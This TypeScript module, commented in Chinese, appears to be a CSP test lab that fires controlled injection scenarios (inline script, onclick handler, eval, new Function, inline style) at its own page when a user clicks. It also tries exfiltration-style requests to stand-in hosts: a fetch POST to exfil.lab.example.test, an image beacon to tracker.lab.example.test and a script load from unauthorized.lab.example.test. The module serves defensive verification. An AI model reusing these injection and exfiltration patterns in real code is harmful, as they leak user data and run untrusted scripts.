/**
 * 安全演练实验室（按需 chunk：chunks/injection-lab.js）。
 *
 * 这是工程中唯一允许出现 eval / Function / 动态 script sink 的模块，且：
 *  - 仅在用户显式点击演练按钮（或「执行全部演练」）时运行，绝无自动执行；
 *  - 每个动作前向同源 /api/probe 发送场景探针，服务端把探针与浏览器 CSP 报告关联；
 *  - 页面通过 securitypolicyviolation 事件即时显示「CSP 已拦截」；
 *  - 严格 CSP（script-src 'self' / style-src 'self'，无 unsafe-*）在浏览器层阻断全部载荷，
 *    恶意标记（window.__LAB_*_PWNED__）永远不会被设置。
 *
 * 合规检查器 config/compliance-check.json 仅对本 chunk 登记了带理由的规则例外，
 * 业务主包与 exporter / stats chunk 零例外。
 */

export type LabScenarioId =
  | 'inline-script'
  | 'inline-handler'
  | 'eval'
  | 'function-ctor'
  | 'inline-style'
  | 'bad-script'
  | 'exfil-fetch'
  | 'exfil-img';

export type LabLogKind = 'info' | 'ok' | 'blocked';

export interface LabLogger {
  info(message: string): void;
  ok(message: string): void;
  blocked(message: string): void;
}

const wait = (ms: number): Promise<void> => new Promise((resolve) => window.setTimeout(resolve, ms));

function timestamp(): string {
  return new Date().toTimeString().slice(0, 8);
}

/** 把日志渲染到页面 #lab-log（textContent，安全）。 */
export function createLabLogger(element: HTMLElement): LabLogger {
  element.replaceChildren();
  const append = (kind: LabLogKind, message: string): void => {
    const line = document.createElement('span');
    line.className = `log-line log-${kind}`;
    line.dataset.testid = 'lab-log-line';
    line.textContent = `[${timestamp()}] ${message}`;
    element.appendChild(line);
    element.scrollTop = element.scrollHeight;
  };
  return {
    info: (m) => append('info', m),
    ok: (m) => append('ok', m),
    blocked: (m) => append('blocked', m),
  };
}

/** 订阅浏览器原生 CSP 违规事件，把拦截事实直接写入演练日志。 */
export function installViolationBridge(logger: LabLogger): () => void {
  const handler = (event: SecurityPolicyViolationEvent): void => {
    logger.blocked(
      `浏览器 CSP 拦截：${event.effectiveDirective || event.violatedDirective}｜blockedURI=${event.blockedURI || 'inline'}｜位置 ${event.sourceFile.split('/').pop() ?? 'document'}:${event.lineNumber}`,
    );
  };
  document.addEventListener('securitypolicyviolation', handler);
  return () => document.removeEventListener('securitypolicyviolation', handler);
}

async function sendProbe(scenario: LabScenarioId, label: string): Promise<void> {
  try {
    await fetch('/api/probe', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ scenario, label, docUri: window.location.href }),
    });
  } catch {
    /* 探针失败不影响演练本身（CSP 报告才是权威证据） */
  }
}

function pwnedMarker(name: string): boolean {
  return (window as unknown as Record<string, unknown>)[name] === true;
}

async function scenarioInlineScript(log: LabLogger): Promise<void> {
  log.info('① 注入内联 <script>，载荷写入 window.__LAB_INLINE_SCRIPT_PWNED__ …');
  await sendProbe('inline-script', '合规页演练：动态注入内联 script');
  const script = document.createElement('script');
  script.dataset.labProbe = 'inline-script';
  script.textContent = 'window.__LAB_INLINE_SCRIPT_PWNED__ = true;';
  document.body.appendChild(script);
  await wait(400);
  if (pwnedMarker('__LAB_INLINE_SCRIPT_PWNED__')) {
    log.blocked('异常：内联脚本竟然执行成功（CSP 未生效！）');
  } else {
    log.ok('内联脚本未执行，恶意标记不存在 —— 已被 script-src \'self\' 阻断并上报');
  }
  script.remove();
}

async function scenarioInlineHandler(log: LabLogger): Promise<void> {
  log.info('② 注入带 onclick 内联事件属性的按钮并触发点击 …');
  await sendProbe('inline-handler', '合规页演练：内联事件处理器');
  const button = document.createElement('button');
  button.type = 'button';
  button.dataset.labProbe = 'inline-handler';
  button.textContent = '演练探针按钮';
  button.setAttribute('style', 'display:none'); // 仅探针，不可见也会触发事件编译检查
  button.setAttribute('onclick', "window.__LAB_HANDLER_PWNED__ = true");
  document.body.appendChild(button);
  button.click();
  await wait(400);
  if (pwnedMarker('__LAB_HANDLER_PWNED__')) {
    log.blocked('异常：内联事件处理器执行成功（CSP 未生效！）');
  } else {
    log.ok('内联事件处理器未编译/未执行 —— 已被 CSP 阻断并上报');
  }
  button.remove();
}

async function scenarioEval(log: LabLogger): Promise<void> {
  log.info('③ 调用 eval() 执行恶意字符串 …');
  await sendProbe('eval', '合规页演练：eval 动态求值');
  try {
    // 受控攻击载荷：严格 CSP 无 'unsafe-eval'，此处会抛错并产生违规报告。
    eval('window.__LAB_EVAL_PWNED__ = true;');
    log.blocked('异常：eval 执行成功（CSP 未生效！）');
  } catch (err) {
    log.blocked(`eval 被浏览器拒绝：${err instanceof Error ? `${err.name}: ${err.message}` : String(err)}`);
  }
  await wait(300);
  log.ok(`恶意标记 __LAB_EVAL_PWNED__=${String(pwnedMarker('__LAB_EVAL_PWNED__'))}`);
}

async function scenarioFunctionCtor(log: LabLogger): Promise<void> {
  log.info('④ 使用 new Function() 编译动态模板 …');
  await sendProbe('function-ctor', '合规页演练：new Function 动态模板');
  try {
    // 受控攻击载荷：老旧模板引擎的典型写法，严格 CSP 同样阻断。
    const factory = new Function('return (window.__LAB_FN_PWNED__ = true);');
    factory();
    log.blocked('异常：new Function 执行成功（CSP 未生效！）');
  } catch (err) {
    log.blocked(`new Function 被浏览器拒绝：${err instanceof Error ? `${err.name}: ${err.message}` : String(err)}`);
  }
  await wait(300);
  log.ok(`恶意标记 __LAB_FN_PWNED__=${String(pwnedMarker('__LAB_FN_PWNED__'))}`);
}

async function scenarioInlineStyle(log: LabLogger): Promise<void> {
  log.info('⑤ 注入 <style> 块与 style="" 属性 …');
  await sendProbe('inline-style', '合规页演练：内联样式注入');
  const style = document.createElement('style');
  style.dataset.labProbe = 'style-block';
  style.textContent = '#lab-log { outline: 6px solid rgb(255, 0, 0); }';
  document.head.appendChild(style);

  const probe = document.createElement('div');
  probe.dataset.labProbe = 'style-attr';
  probe.setAttribute('style', 'color: rgb(255, 0, 0); border: 2px solid red;');
  probe.textContent = '内联样式探针（不应生效）';
  document.body.appendChild(probe);

  await wait(500);
  log.ok('内联样式注入点已派发；style-src \'self\' 应拒绝应用并上报（探针节点随后移除）');
  style.remove();
  probe.remove();
}

async function scenarioBadScript(log: LabLogger): Promise<void> {
  log.info('⑥ 动态插入未授权跨源脚本 https://unauthorized.lab.example.test/…');
  await sendProbe('bad-script', '合规页演练：未授权动态脚本加载');
  const script = document.createElement('script');
  script.dataset.labProbe = 'bad-script';
  script.src = 'https://unauthorized.lab.example.test/lab-payload.js';
  script.addEventListener('error', () => {
    log.blocked('未授权脚本触发 error 回调：加载被 CSP/网络策略拦截');
  });
  document.head.appendChild(script);
  await wait(900);
  log.ok('未授权脚本注入已派发；script-src \'self\' 应在网络请求前阻断并上报');
  script.remove();
}

async function scenarioExfilFetch(log: LabLogger): Promise<void> {
  log.info('⑦ 向未授权外联地址发起 fetch 遥测 …');
  await sendProbe('exfil-fetch', '合规页演练：违规外联 fetch');
  try {
    await fetch('https://exfil.lab.example.test/collect', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ probe: 'lab-exfil-fetch', at: Date.now() }),
    });
    log.blocked('异常：外联 fetch 成功（CSP 未生效！）');
  } catch (err) {
    log.blocked(`外联 fetch 被拒绝：${err instanceof Error ? err.message : String(err)}（connect-src 'self'）`);
  }
}

async function scenarioExfilImage(log: LabLogger): Promise<void> {
  log.info('⑧ 注入未授权图片信标 …');
  await sendProbe('exfil-img', '合规页演练：违规外联图片信标');
  const img = new Image();
  img.dataset.labProbe = 'exfil-img';
  img.addEventListener('error', () => {
    log.blocked('图片信标触发 error：img-src \'self\' 拦截了跨源上报');
  });
  img.src = `https://tracker.lab.example.test/pixel.png?ts=${Date.now()}`;
  await wait(700);
  log.ok('图片信标已派发；违规外联应被阻断并上报');
}

const SCENARIOS: Record<LabScenarioId, (log: LabLogger) => Promise<void>> = {
  'inline-script': scenarioInlineScript,
  'inline-handler': scenarioInlineHandler,
  eval: scenarioEval,
  'function-ctor': scenarioFunctionCtor,
  'inline-style': scenarioInlineStyle,
  'bad-script': scenarioBadScript,
  'exfil-fetch': scenarioExfilFetch,
  'exfil-img': scenarioExfilImage,
};

let bridgeInstalled = false;

/** 执行单个演练场景（由 main 在懒加载本 chunk 后调用）。 */
export async function runScenario(id: string, logElement: HTMLElement): Promise<void> {
  const logger = createLabLogger(logElement);
  if (!bridgeInstalled) {
    installViolationBridge(logger);
    bridgeInstalled = true;
  }
  const scenario = SCENARIOS[id as LabScenarioId];
  if (!scenario) {
    logger.blocked(`未知演练场景: ${id}`);
    return;
  }
  try {
    await scenario(logger);
  } catch (err) {
    logger.blocked(`演练场景异常: ${err instanceof Error ? err.message : String(err)}`);
  }
}

/** 顺序执行全部演练（E2E 与人工一键验证使用）。 */
export async function runAll(logElement: HTMLElement): Promise<void> {
  const logger = createLabLogger(logElement);
  if (!bridgeInstalled) {
    installViolationBridge(logger);
    bridgeInstalled = true;
  }
  logger.info('===== 开始执行全部受控注入演练（严格 CSP 环境） =====');
  const ids = Object.keys(SCENARIOS) as LabScenarioId[];
  for (const id of ids) {
    await SCENARIOS[id](logger);
    await wait(500);
  }
  logger.ok('===== 全部演练派发完成；请查看审计台 /audit/ 中的 CSP 拦截记录 =====');
  (window as unknown as Record<string, boolean>).__LAB_RUN_ALL_DONE__ = true;
}
